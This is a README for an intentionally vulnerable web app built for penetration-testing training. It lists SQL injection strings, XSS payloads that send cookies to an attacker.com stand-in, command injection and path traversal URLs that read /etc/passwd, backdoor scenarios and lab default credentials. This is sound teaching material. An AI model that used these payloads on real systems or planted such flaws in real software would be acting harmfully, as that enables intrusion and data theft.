# 🔓 Vulnerable Web Application - Red Team Training

⚠️ **WARNING: This application contains INTENTIONAL security vulnerabilities. Use ONLY for educational purposes in isolated, non-production environments!**

## Description

This is a deliberately vulnerable web application built with PHP, MySQL, and Vue.js 3 to help security professionals practice red team techniques, penetration testing, and vulnerability exploitation in a safe, legal environment.

## Vulnerabilities Included

### 1. **SQL Injection**
- Login bypass: `admin' OR '1'='1' --`
- Data extraction from search: `' UNION SELECT id,username,password,email,5,6 FROM users--`
- Multiple injection points in posts, comments, and user management

### 2. **Cross-Site Scripting (XSS)**
- Stored XSS in post titles and content
- Stored XSS in comments
- Reflected XSS in search functionality
- Example payload: `<script>alert('XSS')</script>`
- Example cookie stealing: `<img src=x onerror="fetch('http://attacker.com?c='+document.cookie)">`

### 3. **Cross-Site Request Forgery (CSRF)**
- No CSRF tokens on any forms
- State-changing operations can be triggered from external sites

### 4. **Insecure Direct Object References (IDOR)**
- Access any user's data by changing ID parameters
- View/edit/delete resources without authorization
- Examples:
  - `/api.php?request=user&id=1` (view any user)
  - `/api.php?request=delete_post&id=1` (delete any post)

### 5. **Broken Authentication**
- Weak password storage (plaintext)
- No password complexity requirements
- Session fixation vulnerabilities
- Predictable session tokens
- Session ID disclosure in API responses

### 6. **Sensitive Data Exposure**
- Passwords stored in plaintext
- Verbose error messages revealing database structure
- Full user data exposed in API responses
- Debug mode enabled showing stack traces

### 7. **Missing Authorization**
- Admin panel accessible without authentication
- No role-based access controls
- Any user can delete any post
- Users can view all other users' data

### 8. **Security Misconfiguration**
- Default credentials (admin/admin123)
- Debug mode enabled
- Verbose error messages
- Directory listing enabled
- No security headers

### 9. **Command Injection**
- OS command execution: `/api.php?request=exec&cmd=ls -la`
- Examples:
  - `whoami`
  - `cat /etc/passwd`
  - `ls -la /var/www/html`

### 10. **Path Traversal**
- Arbitrary file read: `/api.php?request=file_read&file=/etc/passwd`
- Can read any file the web server has access to

### 11. **Mass Assignment**
- Can modify user roles during profile update
- No field whitelisting
- Privilege escalation vulnerability

### 12. **CORS Misconfiguration**
- `Access-Control-Allow-Origin: *`
- Allows requests from any domain
- Credentials can be stolen by malicious sites

## Setup Instructions

### Prerequisites
- Docker
- Docker Compose

### Installation

1. Clone the repository:
```bash
cd /home/b92c/repos/vulnerable-web-app-exemple
```

2. Start the application:
```bash
docker-compose up -d
```

3. Wait for the database to initialize (about 30 seconds)

4. Access the application:
- **Main App**: http://localhost
- **phpMyAdmin**: http://localhost:8080
  - Server: db
  - Username: root
  - Password: myrootpass

### Default Credentials

- **Admin**: admin / admin123
- **User1**: john / password
- **User2**: alice / 123456
- **User3**: bob / qwerty

## Testing Guide

### SQL Injection Examples

**Login Bypass:**
```
Username: admin' OR '1'='1' --
Password: anything
```

**Extract User Data:**
```
Search: ' UNION SELECT id,username,password,email,role,created_at FROM users--
```

**Extract Table Names:**
```
Search: ' UNION SELECT 1,table_name,3,4,5,6 FROM information_schema.tables--
```

### XSS Examples

**Simple Alert:**
```html
<script>alert('XSS')</script>
```

**Cookie Stealing:**
```html
<img src=x onerror="fetch('http://attacker.com?c='+document.cookie)">
```

**Persistent XSS in Post:**
```html
<img src=x onerror="this.src='http://attacker.com?cookie='+document.cookie">
```

### Command Injection Examples

```
http://localhost/api.php?request=exec&cmd=whoami
http://localhost/api.php?request=exec&cmd=cat%20/etc/passwd
http://localhost/api.php?request=exec&cmd=ls%20-la%20/var/www/html
```

### Path Traversal Examples

```
http://localhost/api.php?request=file_read&file=/etc/passwd
http://localhost/api.php?request=file_read&file=/var/www/html/config.php
http://localhost/api.php?request=file_read&file=../../../etc/hosts
```

### IDOR Examples

```
http://localhost/api.php?request=user&id=1
http://localhost/api.php?request=user&id=2
http://localhost/api.php?request=delete_post&id=1
```

### Privilege Escalation

1. Login as a regular user
2. Go to Users section
3. Edit your own user
4. Change role to "admin"
5. Update - you now have admin privileges

## Attack Scenarios

### Scenario 1: Complete Account Takeover
1. Use SQL injection to dump all usernames and passwords
2. Login as admin
3. Use IDOR to access other users' data
4. Use mass assignment to escalate privileges

### Scenario 2: Data Exfiltration
1. Use SQL injection to extract entire database
2. Use path traversal to read configuration files
3. Use command injection to exfiltrate data to external server

### Scenario 3: Persistent Access
1. Create XSS payload that steals cookies
2. Store in comment/post for persistent execution
3. Hijack admin session when they view the page
4. Create backdoor user account

### Scenario 4: Remote Code Execution
1. Use command injection to explore file system
2. Write PHP backdoor using command injection
3. Access backdoor for persistent RCE

## API Endpoints

- `POST /api.php?request=login` - User login
- `POST /api.php?request=register` - User registration
- `GET /api.php?request=posts` - List all posts
- `GET /api.php?request=posts&search=QUERY` - Search posts
- `POST /api.php?request=posts` - Create new post
- `GET /api.php?request=post&id=ID` - Get single post
- `POST /api.php?request=comment` - Add comment
- `GET /api.php?request=users` - List all users (no auth required!)
- `GET /api.php?request=user&id=ID` - Get user details (IDOR)
- `POST /api.php?request=update_user` - Update user (mass assignment)
- `GET /api.php?request=delete_post&id=ID` - Delete post (no auth)
- `GET /api.php?request=exec&cmd=COMMAND` - Execute OS command
- `GET /api.php?request=file_read&file=PATH` - Read arbitrary file

## Educational Use

This application is designed for:
- Security training and education
- Penetration testing practice
- Red team exercises
- Web application security courses
- OWASP Top 10 demonstrations
- Bug bounty training

## Important Notes

1. **NEVER deploy this in production**
2. **Use only in isolated lab environments**
3. **Do not expose to the internet**
4. **Use for legal, authorized testing only**
5. **This app is intentionally insecure**

## Stopping the Application

```bash
docker-compose down
```

To remove all data:
```bash
docker-compose down -v
```

## Learning Resources

- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [Web Security Academy](https://portswigger.net/web-security)
- [HackTheBox](https://www.hackthebox.com/)
- [TryHackMe](https://tryhackme.com/)

## Disclaimer

This software is provided for educational purposes only. The author is not responsible for any misuse or damage caused by this application. Users must ensure they have proper authorization before testing any security vulnerabilities.

## License

MIT License - Use at your own risk for educational purposes only.
